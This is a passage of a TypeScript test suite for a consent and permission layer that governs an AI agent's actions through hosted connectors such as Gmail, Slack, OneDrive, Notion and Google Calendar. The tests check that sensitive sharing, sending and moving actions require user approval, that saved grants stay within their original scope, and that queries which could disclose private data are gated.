  const meeting = { subject: "Planning", start_date_time: "2026-12-04T12:00:00Z", end_date_time: "2026-12-04T13:00:00Z" };
  const cases: Partial<Record<AppId, Example[]>> = {
    slack: [
      ["SLACK_SEND_MESSAGE", { channel: "C1", markdown_text: "Planning" }, ["postMessage"], "C1"],
      ["SLACK_POST_MESSAGE", { channel: "C1", text: "Planning", thread_ts: "1796200000.000001" }, ["postMessage"], "C1"],
      ["SLACK_SCHEDULE_MESSAGE", { channel: "C1", text: "Planning", post_at: String(Math.floor(Date.now() / 1000) + 3600) }, ["postMessage"], "C1"],
    ],
    "google-meet": [
      ["GOOGLEMEET_CREATE_MEET", {}, ["createMeeting"], null],
      ["GOOGLEMEET_CREATE_MEET", { config: { accessType: "OPEN" } }, ["openMeeting"], null],
    ],
    "microsoft-teams": [
      ["MICROSOFT_TEAMS_TEAMS_POST_CHAT_MESSAGE", { chat_id: "19:chat@thread.v2", content: "Planning" }, ["postMessage"], "19:chat@thread.v2"],
      ["MICROSOFT_TEAMS_TEAMS_POST_CHANNEL_MESSAGE", { team_id: "team", channel_id: "channel", content: "Planning" }, ["postMessage"], "team/channel"],
      ["MICROSOFT_TEAMS_POST_MESSAGE_REPLY", { team_id: "team", channel_id: "channel", message_id: "1", content: "Planning" }, ["postMessage"], "team/channel"],
      ["MICROSOFT_TEAMS_CREATE_MEETING", meeting, ["createMeeting"], null],
      ["MICROSOFT_TEAMS_CREATE_MEETING", { ...meeting, record_automatically: true }, ["openMeeting"], null],
    ],
    zoom: [
      ["ZOOM_CREATE_A_MEETING", { topic: "Planning" }, ["createMeeting"], null],
      ...[{ settings__join__before__host: true }, { settings__waiting__room: false }, { settings__use__pmi: true }, { settings__auto__recording: "cloud" }]
        .map((extra): Example => ["ZOOM_CREATE_A_MEETING", { topic: "Planning", ...extra }, ["openMeeting"], null]),
    ],
    gmail: [
      ["GMAIL_CREATE_EMAIL_DRAFT", { subject: "Planning" }, ["draft"], null],
      ["GMAIL_UPDATE_DRAFT", { draft_id: "draft", body: "Planning" }, ["draft"], null],
      ["GMAIL_CREATE_FILTER", { criteria: { subject: "Planning" }, action: { addLabelIds: ["STARRED"] } }, ["labelFilter"], null],
      ["GMAIL_DELETE_THREAD", { id: "thread" }, ["deleteMail"], null],
      ["GMAIL_SEND_EMAIL", { recipient_email: "guest@example.test", subject: "Planning", body: "Hello", include_signature: false }, ["sendMail"], "guest@example.test"],
    ],
    outlook: [
      ["OUTLOOK_PERMANENT_DELETE_MESSAGE", { message_id: "message" }, ["deleteMail"], null],
      ["OUTLOOK_UPDATE_DRAFT", { message_id: "draft", subject: "Planning" }, ["draft"], null],
      ["OUTLOOK_UPDATE_EMAIL", { message_id: "draft", subject: "Planning" }, ["draft"], null],
      ["OUTLOOK_SEND_EMAIL", { to: "guest@example.test", subject: "Planning", body: "Hello" }, ["sendMail"], "guest@example.test"],
    ],
    "google-calendar": [
      ["GOOGLECALENDAR_CREATE_EVENT", calendar, ["calendarPublish"], "work"],
      ["GOOGLECALENDAR_CREATE_EVENT", { ...calendar, eventType: "focusTime", focusTimeProperties: { autoDeclineMode: "declineNone", chatStatus: "doNotDisturb" } }, ["calendarPublish", "calendarPresence"], "work"],
      ["GOOGLECALENDAR_CREATE_EVENT", { ...calendar, visibility: "public", attendees: ["guest@example.test"], guestsCanModify: true },
        ["calendarPublic", "calendarInvite", "calendarGuestEdit"], "work"],
    ],
    "google-docs": [["GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", { document_id: "doc", edit_docs: [{ deleteTab: { tabId: "tab" } }] }, ["removeContent"], "doc"]],
    "google-slides": [["GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE", { presentationId: "deck", requests: [{ deleteObject: { objectId: "slide" } }] }, ["removeContent"], "deck"]],
    notion: [
      ["NOTION_UPDATE_PAGE", { page_id: "page", archived: true }, ["archivePage"], "page"],
      ["NOTION_UPDATE_ROW_DATABASE", { row_id: "row", delete_row: true }, ["archivePage"], "row"],
      ["NOTION_UPDATE_PAGE", { page_id: "page", archived: false }, ["restorePage"], "page"],
    ],
    "google-drive": [
      ["GOOGLEDRIVE_CREATE_PERMISSION", { file_id: "item", type: "user", role: "reader", email_address: "guest@example.test" }, ["shareRead"], "item"],
      ["GOOGLEDRIVE_CREATE_PERMISSION", { file_id: "item", type: "user", role: "writer", email_address: "guest@example.test" }, ["shareEdit"], "item"],
    ],
    onedrive: [
      ["ONE_DRIVE_INVITE_USER_TO_ITEM", { item_id: "item", recipients: [{ email: "guest@example.test" }], roles: ["read"] }, ["shareRead"], "item"],
      ["ONE_DRIVE_INVITE_USER_TO_ITEM", { item_id: "item", recipients: [{ email: "guest@example.test" }], roles: ["write"] }, ["shareEdit"], "item"],
      ["ONE_DRIVE_CREATE_LINK", { item_id: "item", type: "view", scope: "organization" }, ["orgViewLink"], "item"],
      ["ONE_DRIVE_CREATE_LINK", { item_id: "item", type: "edit", scope: "organization" }, ["orgEditLink"], "item"],
      ["ONE_DRIVE_CREATE_LINK", { item_id: "item", type: "view", scope: "anonymous" }, ["publicViewLink"], "item"],
      ["ONE_DRIVE_CREATE_LINK", { item_id: "item", type: "edit", scope: "anonymous" }, ["publicEditLink"], "item"],
    ],
  };
  for (const app of Object.keys(hosted) as AppId[]) {
    const examples = cases[app] ?? [];
    assert.deepEqual([...new Set(examples.flatMap(row => row[2]))].sort(), supportedChanges(app).sort(), app);
    const { conn, session, step, delivered } = hostedFixture(app);
    for (const [slug, fields, effects, target] of examples) {
      const scopes = effects.map(effect => ({ effect, target }));
      const input = { tools: [step(slug, fields)] };
      const api = (payload: object) => connectionRoutes.request("/connections/" + app, { method: "PATCH",
        headers: { "content-type": "application/json" }, body: JSON.stringify(payload) });
      const run = session();
      try {
        const pending = run.callTool("remember", batch, input, AbortSignal.timeout(2500));
        await setImmediate();
        const card = cards(run).find(c => c.status === "pending");
        assert.deepEqual(card?.sensitiveScopes, scopes, slug);
        assert.ok(run.decide({ partId: card!.id, via: "click", decision: "approve", always: true }));
        const result = await pending;
        assert.equal(result.isError, false, result.text);
        assert.deepEqual(conn.standing.map(g => g.sensitive), scopes);
      } finally { run.stop(); }
      const trials: [typeof input, boolean][] = [[input, true], [{ tools: [step(slug, { ...fields, future_option: true })] }, false]];
      if (slug === "ONE_DRIVE_CREATE_LINK") {
        for (const options of [{ type: fields.type === "edit" ? "view" : "edit" },
          { scope: fields.scope === "anonymous" ? "organization" : "anonymous" }, { retain_inherited_permissions: false }]) {
          trials.push([{ tools: [step(slug, { ...fields, ...options })] }, false]);
        }
      }
      // A saved choice never reaches another channel or chat, nor a less protected meeting.
      for (const key of ["channel", "chat_id", "team_id", "channel_id"]) {
        if (Object.hasOwn(fields, key)) trials.push([{ tools: [step(slug, { ...fields, [key]: "elsewhere" })] }, false]);
      }
      if (effects[0] === "createMeeting") {
        const open = { GOOGLEMEET_CREATE_MEET: { config: { accessType: "OPEN" } }, MICROSOFT_TEAMS_CREATE_MEETING: { record_automatically: true },
          ZOOM_CREATE_A_MEETING: { settings__use__pmi: true } }[slug];
        assert.ok(open, slug);
        trials.push([{ tools: [step(slug, { ...fields, ...open })] }, false]);
      }
      if (slug === "ONE_DRIVE_INVITE_USER_TO_ITEM") {
        trials.push([{ tools: [step(slug, { ...fields, require_sign_in: false })] }, false]);
      }
      for (const [request, allowed] of trials) {
        const unattended = session(true), before = delivered.length;
        try {
          assert.equal((await unattended.callTool("scheduled", batch, request)).isError, !allowed, slug);
          assert.equal(delivered.length - before, Number(allowed), slug);
        } finally { unattended.stop(); }
      }
      for (const grant of Array.from(conn.standing)) assert.equal((await api({ standingDecision: { ...grant, allow: false } })).status, 200);
      const revoked = session(true), before = delivered.length;
      try { assert.ok((await revoked.callTool("revoked", batch, input)).isError); } finally { revoked.stop(); }
      assert.equal(delivered.length, before);
    }
  }
});

it("only exposes supported sensitive permissions for an active account and reloads them without widening scope", async () => {
  resetUser(LOCAL_USER);
  for (const conn of user(LOCAL_USER).connections) {
    const effects = supportedChanges(conn.app);
    if (!effects.length) continue;
    const id = "account-" + conn.app, connectedAt = 5;
    Object.assign(conn, { state: "ready", access: "ask", accounts: [{ id, composioId: id, label: "Work", status: "active", connectedAt }] });
    const change = (data: object) => connectionRoutes.request("/connections/" + conn.app, { method: "PATCH",
      headers: { "content-type": "application/json" }, body: JSON.stringify(data) });
    for (const effect of effects) {
      const { kind, targeted } = sensitiveChanges[effect];
      const saved = { accountId: id, connectedAt, kind, sensitive: { effect, target: effect === "sendMail" ? "recipient@example.test" : targeted ? "selected item" : null } };
      assert.equal((await change({ standingDecision: { ...saved, allow: true } })).status, 200, effect);
      assert.ok(liveStandingGrants(conn, JSON.parse(JSON.stringify(conn.standing))).some(g =>
        g.sensitive?.effect === effect && g.sensitive.target === saved.sensitive.target), effect);
      assert.equal((await change({ standingDecision: { ...saved, connectedAt: 6, allow: true } })).status, 409);
      assert.equal((await change({ standingDecision: { ...saved, kind: kind === "send" ? "write" : "send", allow: true } })).status, 409);
      if (effect === "sendMail" || effect === "postMessage") {
        assert.equal((await change({ standingDecision: { ...saved, sensitive: { effect, target: null }, allow: true } })).status, 409);
      }
      if (effect === "sendMail") {
        assert.equal((await change({ standingDecision: { ...saved, sensitive: { effect, target: "selected item" }, allow: true } })).status, 409);
      }
    }
    assert.equal(conn.standing.length, effects.length);
    conn.state = "disabled";
    assert.deepEqual(liveStandingGrants(conn, conn.standing), []);
    const before = [...conn.standing];
    for (const grant of before) assert.equal((await change({ standingDecision: { ...grant, allow: false } })).status, 200);
    assert.deepEqual(conn.standing, []);
  }
});

it("separates publishing default and explicitly public calendar events across grants, locales and schedules", async () => {
  const { conn, session, step, delivered } = hostedFixture("google-calendar");
  const create = "GOOGLECALENDAR_CREATE_EVENT";
  const event = { calendar_id: "primary", summary: "Planning", description: "Project details", start_datetime: "2026-12-04T12:00:00Z", end_datetime: "2026-12-04T13:00:00Z", attendees: [] };
  for (const access of ["read", "ask", "write"] as const) for (const scheduled of [false, true]) {
    conn.access = access;
    conn.standing = [{ kind: "share", accountId: "ca_fixture", connectedAt: 1, sensitive: { effect: "calendarPublish", target: "primary" } }, { kind: "invite", accountId: "ca_fixture", connectedAt: 1 }];
    for (const visibility of ["default", "private", "public", "future"] as const) {
      for (const locale of ["en", "pt-BR"] as const) {
        user(LOCAL_USER).settings.locale = locale;
        const run = session(scheduled);
        const asks = access !== "read" && !scheduled && visibility === "public";
        for (const approve of asks ? [false, true] : [false]) {
          const before = delivered.length;
          const args = { ...event, visibility };
          const rows = approve ? [step("GOOGLECALENDAR_LIST_CALENDARS", {}), step(create, args)] : [step(create, args)];
          const work = run.callTool(String(approve), batch, { tools: rows }, AbortSignal.timeout(2000));
          if (asks) {
            const card = await decide(run, "share", approve);
            assert.deepEqual(card.sensitiveScopes, [{ effect: "calendarPublic", target: "primary" }]);
            assert.equal(Boolean(card.partial), approve);
            assert.match(JSON.stringify(card.fields), locale === "en" ? /Everyone with access to this calendar/ : /Todas as pessoas com acesso/);
            assert.deepEqual(JSON.parse(card.details!).at(-1).with, args);
          }
          const result = await work;
          const allowed = access !== "read" && (visibility === "default" || visibility === "private" || (asks && approve));
          assert.equal(result.isError, !allowed, result.text);
          assert.equal(delivered.length - before, Number(allowed));
          if (allowed) assert.deepEqual((delivered.at(-1)!.tools as {arguments: object}[]).at(-1)!.arguments, args);
        }
        run.stop();
      }
    }
  }
});

it("hands moves between OneDrive folders to the provider and preserves in-place renames", async () => {
  const folders: Record<string, string[]> = { personal: ["owner"], team: ["owner", "teammate"] };
  const file = { name: "Minutes.txt", parent: "personal" };
  const rename = "ONE_DRIVE_UPDATE_DRIVE_ITEM_METADATA";
  const { conn, session, step, delivered } = hostedFixture("onedrive", (slug, args) => {
    if (slug === rename && typeof args.name === "string") file.name = args.name;
    const dest = (args.parentReference as { id?: string } | undefined)?.id ?? args.parent_reference_id;
    if (typeof dest === "string") file.parent = dest;
    return {};
  });
  const item = { item_id: "minutes", name: "Planning.txt" };
  for (const access of ["read", "ask", "write"] as const) for (const scheduled of [false, true]) {
    conn.access = access;
    conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
    for (const dest of Object.keys(folders)) {
      for (const move of [step("ONE_DRIVE_MOVE_ITEM", { itemId: "minutes", parentReference: { id: dest } }),
        step(rename, { ...item, parent_reference_id: dest }), step(rename, { ...item, parent_reference_drive_id: "drive" })]) {
        const run = session(scheduled), before = delivered.length;
        const result = await run.callTool("move", batch, { tools: [step(rename, item), move] }, AbortSignal.timeout(1500));
        assert.ok(result.isError);
        assert.equal(delivered.length, before);
        assert.deepEqual(cards(run), []);
        assert.deepEqual(folders[file.parent], ["owner"]);
        run.stop();
      }
    }
    const run = session(scheduled), before = delivered.length;
    const result = await run.callTool("rename", batch, { tools: [step(rename, item)] }, AbortSignal.timeout(1500));
    assert.equal(result.isError, access === "read", result.text);
    assert.equal(delivered.length - before, Number(access !== "read"));
    if (access !== "read") assert.equal(file.name, item.name);
    assert.deepEqual(folders[file.parent], ["owner"]);
    run.stop();
  }
});

it("honors the configured read policy for routine Notion filters and reviews unfamiliar or cross-source data separately", async () => {
  const { conn, session, step, delivered } = hostedFixture("notion");
  conn.access = "read";
  conn.disclosurePolicy = "ask";
  const query = (run: RunSession, id: string, filter: object) => {
    run.recordUserRequest("Query tasks with Done unchecked and Count greater than 2");
    return run.callTool(id, batch, { tools: [step("NOTION_QUERY_DATA_SOURCE", { data_source_id: "tasks", filter })] }, AbortSignal.timeout(2000));
  };
  const checkbox = { property: "Done", checkbox: { equals: false } };
  for (const readPolicy of ["allow", "chat", "each"] as const) {
    conn.readPolicy = readPolicy;
    const run = session(), before = delivered.length;
    for (const [i, filter] of [checkbox, checkbox, { and: [checkbox, { property: "Count", number: { greater_than: 2 } }] }].entries()) {
      const work = query(run, "filter-" + i, filter);
      if (readPolicy === "each" || (readPolicy === "chat" && i === 0)) {
        const card = await decide(run, "read", true);
        assert.equal(card.readDuration, readPolicy === "each" ? "once" : "chat");
      }
      const result = await work;
      assert.equal(result.isError, false, result.text);
    }
    assert.equal(cards(run).length, readPolicy === "allow" ? 0 : readPolicy === "chat" ? 1 : 3);
    assert.equal(delivered.length - before, 3);
    run.stop();
    const scheduled = session(true);
    const unattended = await query(scheduled, "scheduled-filter", checkbox);
    assert.equal(unattended.isError, readPolicy !== "allow", unattended.text);
    assert.equal(delivered.length - before, readPolicy === "allow" ? 4 : 3);
    scheduled.stop();
  }
  conn.readPolicy = "allow";
  const run = session();
  const before = delivered.length;
  const unfamiliar = query(run, "future", { property: "Done", checkbox: { future_condition: true } });
  const unverified = await decide(run, "read", false);
  assert.equal(unverified.oneTimeReason, "unverified-tool");
  assert.equal(unverified.canAlways, false);
  assert.ok((await unfamiliar).isError);
  run.stop();
  const crossSource = session(false, ["notes"]);
  const privateFilter = query(crossSource, "disclosure", { property: "Title", title: { equals: "Details from the notes" } });
  const disclosure = await decide(crossSource, "read", false);
  assert.equal(disclosure.reason, "read-disclosure");
  assert.equal(disclosure.remember?.kind, "disclosure-trust");
  assert.match(disclosure.details!, /Details from the notes/);
  assert.ok((await privateFilter).isError);
  assert.equal(delivered.length, before);
  crossSource.stop();
});

// Keep independent examples for visibility and parent controls wherever a hosted provider introduces them.
// The operation inventory separately requires a full dispatch example for every shipped action.
it("requires effect-changing examples for advertised audience and parent controls", () => {
  const examples: Record<string, Record<string, [unknown, "write" | "share" | "handoff"][]>> = {
    GOOGLECALENDAR_CREATE_EVENT: { visibility: [["private", "write"], ["default", "write"], ["public", "share"], ["future", "handoff"]] },
    GOOGLECALENDAR_PATCH_EVENT: { visibility: [["public", "handoff"], ["private", "handoff"]] },
    GOOGLEDRIVE_CREATE_PERMISSION: { allow_file_discovery: [[true, "share"], [false, "share"]] },
    GOOGLEDRIVE_UPLOAD_FILE: { folder_to_upload_to: [["folder-personal", "handoff"], ["folder-team", "handoff"]] },
    OUTLOOK_MOVE_MESSAGE: { destination_id: [["inbox", "handoff"], ["archive", "handoff"], ["DeletedItems", "handoff"], ["other", "handoff"]] },
    GOOGLESHEETS_CREATE_GOOGLE_SHEET1: { folder_id: [["personal", "handoff"], ["team", "handoff"]],
      folder_name: [["Personal", "handoff"], ["Team", "handoff"]] },
    ONE_DRIVE_ONEDRIVE_UPLOAD_FILE: { folder: [["Personal", "handoff"], ["Team", "handoff"]] },
    ONE_DRIVE_MOVE_ITEM: { parentReference: [[{ id: "personal" }, "handoff"], [{ id: "team" }, "handoff"]] },
    ONE_DRIVE_UPDATE_DRIVE_ITEM_METADATA: { parent_reference_id: [["personal", "handoff"], ["team", "handoff"]],
      parent_reference_drive_id: [["own", "handoff"], ["shared", "handoff"]] },
  };
  const audienceOrParent = /^(?:visibility|audience|public|ispublic|sharing(scope|type)|allowfilediscovery|folder(?:id|name|touploadto)?|destination(?:id|folder)?|(?:new)?parent(?:reference)?(?:drive)?id|parentreference)$/;
  for (const [slug, params] of Object.entries(hostedParameterContracts)) {
    if (!Object.values(actions).some(group => Object.values(group).flat().includes(slug))) continue;
    const fields = Object.values(params).join(" ").split(" ").filter(f => audienceOrParent.test(f.replaceAll("_", "").toLowerCase()));
    assert.deepEqual(fields.sort(), Object.keys(examples[slug] ?? {}).sort(), slug + " needs value-specific permission tests");
  }
  for (const [slug, fields] of Object.entries(examples)) for (const [field, cases] of Object.entries(fields)) {
    const base = Object.values(hostedExamples).flat().find(([id]) => id === slug)?.[2];
    assert.ok(base, slug);
    for (const [value, expected] of cases) {
      const fixture: Record<string, unknown> = slug === "GOOGLECALENDAR_CREATE_EVENT" ? { ...base, attendees: [] }
        : slug === "GOOGLEDRIVE_CREATE_PERMISSION" ? { file_id: "file-1", role: "reader", type: "domain", domain: "example.test" } : base;
      const args = { ...fixture, [field]: value };
      assert.equal(unsupportedDelivery(slug, args) ? "handoff" : catalogEffect(slug, args), expected, slug + " " + field + " " + JSON.stringify(value));
    }
  }
});

it("keeps a destination's existing readers outside ordinary write grants across hosted apps", async () => {
  for (const [app, safe, requests] of [
    ["outlook", ["OUTLOOK_UPDATE_EMAIL", { message_id: "meeting", is_read: true }], [
      ["OUTLOOK_MOVE_MESSAGE", { message_id: "meeting", destination_id: "inbox" }],
      ["OUTLOOK_MOVE_MESSAGE", { message_id: "meeting", destination_id: "shared-team" }],
      ["OUTLOOK_COPY_MESSAGE", { message_id: "meeting", destination_id: "archive" }]]],
    ["google-sheets", ["GOOGLESHEETS_CREATE_GOOGLE_SHEET1", { title: "Minutes" }], [
      ["GOOGLESHEETS_CREATE_GOOGLE_SHEET1", { title: "Minutes", folder_id: "team" }],
      ["GOOGLESHEETS_CREATE_GOOGLE_SHEET1", { title: "Minutes", folder_name: "Team" }]]],
    ["notion", ["NOTION_UPDATE_PAGE", { page_id: "meeting", properties: { Name: { title: [{ text: { content: "Minutes" } }] } } }], [
      ["NOTION_MOVE_PAGE", { page_id: "meeting", parent: "team" }]]],
  ] as const) {
    const { conn, session, step, delivered } = hostedFixture(app);
    for (const access of ["ask", "write", "read"] as const) for (const scheduled of [false, true]) {
      conn.access = access;
      conn.standing = [{ kind: "write", accountId: "ca_fixture", connectedAt: 1 }];
      const run = session(scheduled), before = delivered.length;
      for (const [slug, fields] of requests) for (const mixed of [true, false]) {
        const steps = [step(slug, fields)];
        if (mixed) steps.unshift(step(safe[0], safe[1]));
        const out = await run.callTool(slug + mixed, batch, { tools: steps }, AbortSignal.timeout(1500));
        assert.ok(out.isError, slug);
        assert.equal(delivered.length, before);
        assert.deepEqual(cards(run), []);
      }
      const control = await run.callTool("control", batch, { tools: [step(safe[0], safe[1])] }, AbortSignal.timeout(1500));
      assert.equal(control.isError, access === "read", control.text);
      assert.equal(delivered.length - before, Number(access !== "read"));
      run.stop();
    }
  }
});

it("honors ordinary Notion sort controls under every read setting for both hosted query contracts", async () => {
  const { conn, session, step, delivered } = hostedFixture("notion");
  conn.access = "read"; conn.disclosurePolicy = "ask";
  const resource = "973f4400-1234-4567-a890-123456789012";
  for (const [slug, selector] of [["NOTION_QUERY_DATABASE", "database_id"], ["NOTION_QUERY_DATA_SOURCE", "data_source_id"]]) {
    for (const policy of ["allow", "chat", "each"] as const) for (const scheduled of [false, true]) {
      conn.readPolicy = policy;
      const run = session(scheduled, ["notes"]);
      run.recordUserRequest("Sort " + resource + " by Due.");
      for (const [i, ascending] of [true, false].entries()) {
        const sorts = slug === "NOTION_QUERY_DATABASE" ? [{ property_name: "Due", ascending }]
          : [{ property: "Due", direction: ascending ? "ascending" : "descending" }];
        const args = { [selector]: resource, sorts };
        const before = delivered.length;
        const call = run.callTool("sort" + i, batch, { tools: [step(slug, args)] }, AbortSignal.timeout(1500));
        const asks = policy === "each" || (policy === "chat" && i === 0);
        if (!scheduled && asks) assert.ok((await decide(run, "read", true)).readDuration);
        const out = await call;
        assert.equal(out.isError, scheduled && policy !== "allow", out.text);
        assert.equal(delivered.length - before, Number(!out.isError));
        if (!out.isError) assert.deepEqual((delivered.at(-1)!.tools as { arguments: object }[])[0].arguments, args);
        if (out.isError) break;
      }
      run.stop();
    }
  }
});

it("checks private metadata in every hosted connector's ordinary reads without scanning local account selection", async () => {
  const identifier = "fixture-owner@example.test";
  const queries: Record<keyof typeof hosted, [string, string]> = {
    "google-meet": ["GOOGLEMEET_GET_MEET", "space_name"], "microsoft-teams": ["MICROSOFT_TEAMS_SEARCH_MESSAGES", "query"],
    zoom: ["ZOOM_GET_A_MEETING", "meeting_id"],
    gmail: ["GMAIL_FETCH_EMAILS", "query"], outlook: ["OUTLOOK_SEARCH_MESSAGES", "query"],
    "google-drive": ["GOOGLEDRIVE_FIND_FILE", "q"], "google-sheets": ["GOOGLESHEETS_LOOKUP_SPREADSHEET_ROW", "query"],
    "google-docs": ["GOOGLEDOCS_SEARCH_DOCUMENTS", "query"], "google-slides": ["GOOGLESLIDES_PRESENTATIONS_GET", "presentationId"],
    "google-calendar": ["GOOGLECALENDAR_FIND_EVENT", "query"], notion: ["NOTION_SEARCH_NOTION_PAGE", "query"],
    slack: ["SLACK_SEARCH_MESSAGES", "query"], onedrive: ["ONE_DRIVE_ONEDRIVE_FIND_FILE", "name"],
  };
  for (const app of Object.keys(queries) as (keyof typeof hosted)[]) {
    const { conn, session, delivered } = hostedFixture(app);
    conn.accounts![0].label = identifier;
    for (const policy of ["ask", "trust"] as const) {
      conn.disclosurePolicy = policy;
      const run = session();
      run.recordUserRequest("Find public");
      run.recordPromptMetadata(identifier);
      const [slug, field] = queries[app];
      const call = (id: string, value: string) => run.callTool(id, batch,
        { tools: [{ tool_slug: slug, account: identifier, arguments: { [field]: value } }] }, AbortSignal.timeout(2000));
      const before = delivered.length;
      assert.equal((await call("ordinary", "public")).isError, false, app);
      assert.equal(cards(run).length, 0, app);
      const work = call("private", identifier);
      if (policy === "ask") {
        const card = await decide(run, "read", false);
        assert.equal(card.reason, "read-disclosure");
        assert.equal(card.canAlways, true);
        assert.equal(card.disclosureTrustTarget?.kind, "connection");
        assert.match(card.details!, /fixture-owner/);
        assert.ok((await work).isError);
        assert.equal(delivered.length - before, 1);
      } else {
        assert.equal((await work).isError, false, app);
        assert.equal(cards(run).length, 0, app);
        assert.equal(delivered.length - before, 2);
      }
      run.stop();
    }
  }
});

it("keeps ordinary reads scoped to the account that supplied an identifier and honors Always trust and mid-flight revocation", async () => {
  const email = "fixture-person@example.test";
  const { conn, session, step, delivered } = hostedFixture("outlook", () => ({ value: [{ id: "msg_1" }], from: email }));
  conn.readPolicy = "allow";
  conn.disclosurePolicy = "ask";
  conn.accounts!.push({ ...conn.accounts![0], id: "second", composioId: "ca_second", label: "Second" });
  const run = session();
  run.recordUserRequest("Search for public");
  const query = (value: string, account = "ca_fixture") => ({
    tools: [{ ...step("OUTLOOK_SEARCH_MESSAGES", { query: value }), account }],
  });
  const getMsg = (account = "ca_fixture") => ({
    tools: [{ ...step("OUTLOOK_GET_MESSAGE", { message_id: "msg_1" }), account }],
  });
  try {
    assert.equal((await run.callTool("fetch", batch, query("public"), AbortSignal.timeout(1500))).isError, false);
    assert.equal((await run.callTool("same", batch, getMsg("ca_fixture"), AbortSignal.timeout(1500))).isError, false);
    assert.deepEqual(cards(run), []);
    const other = run.callTool("other", batch, query(email, "ca_second"), AbortSignal.timeout(2000));
    const crossCard = await decide(run, "read", false);
    assert.equal(crossCard.reason, "read-disclosure");
    assert.equal(crossCard.canAlways, true);
    assert.deepEqual(crossCard.disclosureTrustTarget, { kind: "connection", app: "outlook", label: "Outlook" });
    assert.ok((await other).isError);

    for (let page = 0; page < 3; page++) run.recordPromptSource("notes", false,
      Array.from({ length: 100 }, (_, i) => `fixture-${page}-${i}@example.test`).join(" "));
    const late = "late-profile@example.test";
    run.recordPromptMetadata(late);
    assert.ok(run.trackedPrivateTokens.includes(late));

    // Mid-flight revocation from "trust" back to "ask" between gate() and execute() stops delivery cleanly.
    conn.disclosurePolicy = "trust";
    assert.equal(await run.gate("paused", batch, query(late)), null);
    conn.disclosurePolicy = "ask";
    const stale = await run.execute("paused", batch, query(late));
    assert.ok(stale.isError);
    assert.equal(delivered.length, 2);

    // Repeating under "ask" prompts with Always trust opt-in; clicking approve + always saves trust for subsequent searches.
    const repeat = run.callTool("repeat", batch, query(late), AbortSignal.timeout(2000));
    await setImmediate();
    const repeatCard = cards(run).find(p => p.status === "pending")!;
    assert.equal(repeatCard.reason, "read-disclosure");
    assert.equal(repeatCard.canAlways, true);
    assert.equal(run.decide({ partId: repeatCard.id, decision: "approve", always: true, via: "click" }), true);
    assert.equal((await repeat).isError, false);
    assert.equal(conn.disclosurePolicy, "trust");
    assert.equal((await run.callTool("after-trust", batch, query(email, "ca_second"), AbortSignal.timeout(1500))).isError, false);
    assert.equal(delivered.length, 4);
  } finally { run.stop(); }
});

for (const app of directMailApps) {
  it(app + " binds message placement and private query consent to the actual destination", async t => {
    resetUser(LOCAL_USER);
    const broker = startTestBroker(); t.after(() => broker.close());
    const email = "direct-reader@example.test";
    const account = await upsertDirectSecretAsync(LOCAL_USER, { app, email, password: "fixture", ...serverFixture(app) });
    const conn = user(LOCAL_USER).connections.find(c => c.app === app)!;
    Object.assign(conn, { access: "write", readPolicy: "allow", disclosurePolicy: "trust",
      standing: [{ kind: "write", accountId: account.id, connectedAt: account.connectedAt }] });
    const recorded: { op: string; args: Record<string, unknown> }[] = [];
    let archive = "Team/Archives";
    t.mock.method(broker.client, "call", async (method: string, params: { op: string; accountId: string; args: Record<string, unknown> }) => {
      assert.equal(method, "direct.mailOp");
      assert.equal(params.accountId, account.id);
      if (params.op === "placement") {
        const boxes = [["Team/Trash", "\\Trash"], ["Correo no deseado", "\\Junk"], ["Team/Projects", ""], [archive, "\\Archive"]]
          .map(([path, flag]) => ({ path, flags: new Set([flag]) }));
        return mailPlacement({ list: async () => boxes } as ImapFlow, params.args.action, params.args.destination_folder);
      }
      recorded.push(params);
      return params.op === "search" ? [] : { note: "Done" };
    });
    const tools = buildDirectMailTools(app), prefix = app.replace("-", "_") + "_";
    const make = (unattended = false) => new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, tools, { unattended });
    const base = { uid: 5, uid_validity: "10", folder: "INBOX", account: email };
    for (const locale of ["en", "pt-BR"] as const) {
      user(LOCAL_USER).settings.locale = locale;
      for (const [action, kind, folder] of [["archive", "share", archive], ["move", "share", "Team/Projects"], ["trash", "delete", "Team/Trash"]] as const) {
        const tool = prefix + (action === "trash" ? "delete_message" : "update_message");
        const args = { ...base, ...(action === "trash" ? {} : { action }), ...(action === "move" ? { destination_folder: folder } : {}) };
        for (const mode of ["read-only", "scheduled", "deny", "approve"]) {
          conn.access = mode === "read-only" ? "read" : "write";
          const run = make(mode === "scheduled"), before = recorded.length;
          const call = run.callTool("move", tool, args, AbortSignal.timeout(2000));
          if (mode === "approve" || mode === "deny") {
            const card = await decide(run, kind, mode === "approve");
            assert.deepEqual(card.sensitiveScopes, [{ effect: kind === "delete" ? "trashMail" : "moveMail", target: folder }]);
            assert.equal(JSON.parse(card.details!).destination_folder, folder);
            assert.ok(card.fields.some(f => f.label === (locale === "en" ? "Who can see this" : "Quem poderá ver") && f.value.includes(folder)));
          }
          assert.equal((await call).isError, mode !== "approve", app + " " + mode);
          assert.equal(recorded.length - before, Number(mode === "approve"));
          if (mode === "approve") assert.deepEqual(recorded.at(-1)?.args.reviewedPlacement, { folder, kind });
          run.stop();
        }
      }
    }
    const junk = "Correo no deseado";
    const grantTrash = { kind: "delete" as const, accountId: account.id, connectedAt: account.connectedAt,
      sensitive: { effect: "trashMail" as const, target: null } };
    conn.standing!.push(grantTrash);
    const moveTo = (run: RunSession, destination_folder: string) => run.callTool("move-to-folder", prefix + "update_message",
      { ...base, action: "move", destination_folder }, AbortSignal.timeout(2000));
    for (const folder of ["Team/Trash", junk]) {
      const scheduled = make(true), before = recorded.length;
      assert.equal((await moveTo(scheduled, folder)).isError, folder === junk);
      assert.equal(recorded.length - before, Number(folder !== junk));
      scheduled.stop();
    }
    const interactive = make();
    const pending = moveTo(interactive, junk);
    assert.deepEqual((await decide(interactive, "delete", false)).sensitiveScopes, [{ effect: "junkMail", target: junk }]);
    assert.ok((await pending).isError);
    interactive.stop();
    conn.standing!.push({ ...grantTrash, sensitive: { effect: "junkMail", target: null } });
    const junkSchedule = make(true);
    assert.equal((await moveTo(junkSchedule, junk)).isError, false);
    junkSchedule.stop();
    const run = make(); t.after(() => run.stop());
    const args = { ...base, action: "archive" };
    const before = recorded.length;
    const gate = run.gate("changed", prefix + "update_message", args);
    await decide(run, "share", true); assert.equal(await gate, null);
    archive = "Other/Archives";
    assert.ok((await run.execute("changed", prefix + "update_message", args)).isError);
    assert.equal(recorded.length, before);
